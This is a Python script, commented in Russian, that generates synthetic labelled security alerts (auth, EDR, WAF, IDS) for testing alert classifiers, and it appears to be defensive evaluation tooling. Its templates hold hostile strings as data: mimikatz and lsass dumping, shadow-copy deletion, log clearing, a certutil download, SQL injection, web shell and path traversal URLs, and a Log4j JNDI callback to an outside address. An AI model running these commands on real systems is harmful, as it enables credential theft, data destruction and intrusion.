#!/usr/bin/env python3
"""Генератор синтетического набора оповещений СЗИ с эталонными вердиктами (data/open/alerts).

Метки: benign / suspicious / malicious. Поля, контролируемые нарушителем:
auth – username; waf – url, user_agent; edr – cmdline; ids – payload_excerpt.
Около 3 % сообщений намеренно повторяются с другим id и временем (для тестов на дубликаты
между выборками). Генерация детерминирована (зерно 20261116).

  python gen_alerts.py --n 600 --out alerts.jsonl
"""
from __future__ import annotations

import argparse
import json
import random
from datetime import datetime, timedelta

HOSTS = ["ws-acc-014", "ws-dev-031", "srv-db-02", "srv-web-01", "srv-dc-01", "ws-hr-007", "srv-file-03"]
USERS = ["ivanova.a", "petrov.s", "sidorov.k", "admin.ops", "svc_backup", "kuznetsova.m", "orlov.d"]

T = {
    "auth": {
        "benign": [("Неудачный вход: неверный пароль (1 попытка)", 1), ("Успешный вход после смены пароля", 0),
                   ("Неудачный вход: истек срок действия пароля", 1)],
        "suspicious": [("Серия неудачных входов: {k} попыток за 5 минут", 2), ("Вход из нетипичной страны", 0),
                       ("Неудачные входы под несуществующими учетными записями", 3)],
        "malicious": [("Успешный вход после {k} неудачных попыток (подбор пароля)", 2),
                      ("Вход учетной записи отключенного сотрудника с внешнего адреса", 0)],
    },
    "edr": {
        "benign": [r"C:\Windows\System32\svchost.exe -k netsvcs -p", r"C:\Program Files\7-Zip\7z.exe x report.zip",
                   "powershell.exe Get-ChildItem C:\\Reports", r"C:\Windows\System32\msiexec.exe /i agent.msi /qn"],
        "suspicious": ["powershell.exe -NoProfile -WindowStyle Hidden -enc SQBFAFgA...", "certutil.exe -urlcache -f http://{ip}/a.txt a.txt",
                       "wmic.exe /node:{ip} process call create cmd.exe", "rundll32.exe C:\\Users\\Public\\x.dll,Start"],
        "malicious": ["vssadmin.exe delete shadows /all /quiet", "mimikatz.exe privilege::debug sekurlsa::logonpasswords",
                      "procdump.exe -ma lsass.exe C:\\Temp\\l.dmp", "wevtutil.exe cl Security"],
    },
    "waf": {
        "benign": [("/index.php?page=news", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/128.0", 200),
                   ("/api/v1/items?limit=20", "okhttp/4.12.0", 200), ("/static/app.css", "Mozilla/5.0 (X11; Linux x86_64) Chrome/131.0", 304)],
        "suspicious": [("/index.php?id=1'", "sqlmap/1.8.4#stable (https://sqlmap.org)", 403), ("/.env", "Mozilla/5.0 zgrab/0.x", 404),
                       ("/wp-login.php", "Nikto/2.5.0", 404)],
        "malicious": [("/index.php?id=1 UNION SELECT username,password FROM users--", "Mozilla/5.0", 200),
                      ("/upload/shell.php?cmd=id", "curl/8.5.0", 200),
                      ("/api/v1/export?file=../../../../etc/passwd", "python-requests/2.32", 200)],
    },
    "ids": {
        "benign": [("ET INFO Session Traversal Utilities for NAT (STUN Binding Request)", "STUN binding"),
                   ("ET POLICY Dropbox.com Offsite File Backup in Use", "TLS SNI dropbox.com")],
        "suspicious": [("ET SCAN Nmap Scripting Engine User-Agent Detected", "User-Agent: Nmap Scripting Engine"),
                       ("ET POLICY DNS Query to .onion proxy Domain", "query: x.onion.ws")],
        "malicious": [("ET MALWARE Cobalt Strike Beacon Observed", "GET /submit.php?id=..."),
                      ("ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228)", "${{jndi:ldap://{ip}/a}}")],
    },
}
SEV = {"benign": "low", "suspicious": "medium", "malicious": "high"}


def ip(rng):
    return f"{rng.choice([45, 91, 185, 194])}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}"


def make(rng, i, ts, label):
    src = rng.choice(list(T))
    host, user = rng.choice(HOSTS), rng.choice(USERS)
    rec = {"id": f"A-{i:05d}", "ts": ts.strftime("%Y-%m-%dT%H:%M:%S"), "source": src, "host": host}
    if src == "auth":
        msg, _ = rng.choice(T[src][label])
        rec.update(username=user if label == "benign" or rng.random() < .6 else rng.choice(["administrator", "test", "root", user]),
                   src_ip=ip(rng), message=msg.format(k=rng.randint(12, 80)))
    elif src == "edr":
        rec.update(user=user, cmdline=rng.choice(T[src][label]).format(ip=ip(rng)),
                   message=f"Запуск процесса на {host}")
    elif src == "waf":
        url, ua, code = rng.choice(T[src][label])
        rec.update(src_ip=ip(rng), method="GET", url=url, user_agent=ua, status=code,
                   message=f"WAF: запрос к {url.split('?')[0]}")
    else:
        sig, payload = rng.choice(T[src][label])
        rec.update(src_ip=ip(rng), dst_ip=f"10.0.{rng.randint(0, 9)}.{rng.randint(2, 250)}",
                   signature=sig, payload_excerpt=payload.format(ip=ip(rng)), message=f"IDS: {sig}")
    rec["vendor_severity"] = SEV[label] if rng.random() < .7 else rng.choice(list(SEV.values()))
    rec["label"] = label
    return rec


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--n", type=int, default=600)
    ap.add_argument("--out", default="alerts.jsonl")
    ap.add_argument("--seed", type=int, default=20261116)
    a = ap.parse_args()
    rng = random.Random(a.seed)
    start, span = datetime(2026, 1, 1), 181 * 24 * 3600
    times = sorted(start + timedelta(seconds=rng.randint(0, span)) for _ in range(a.n))
    labels = rng.choices(["benign", "suspicious", "malicious"], weights=[0.55, 0.28, 0.17], k=a.n)
    recs = [make(rng, i + 1, t, l) for i, (t, l) in enumerate(zip(times, labels))]
    # дубликаты: то же содержание, другой id и время (типичный источник утечки при разбиении)
    for k in rng.sample(range(len(recs) // 2), k=max(1, a.n * 3 // 100)):
        j = rng.randrange(len(recs) // 2, len(recs))
        dup = {f: v for f, v in recs[k].items() if f not in ("id", "ts")}
        recs[j] = {"id": recs[j]["id"], "ts": recs[j]["ts"], **dup}
    with open(a.out, "w", encoding="utf-8") as f:
        for r in recs:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
    print(f"{len(recs)} оповещений → {a.out}")


if __name__ == "__main__":
    main()
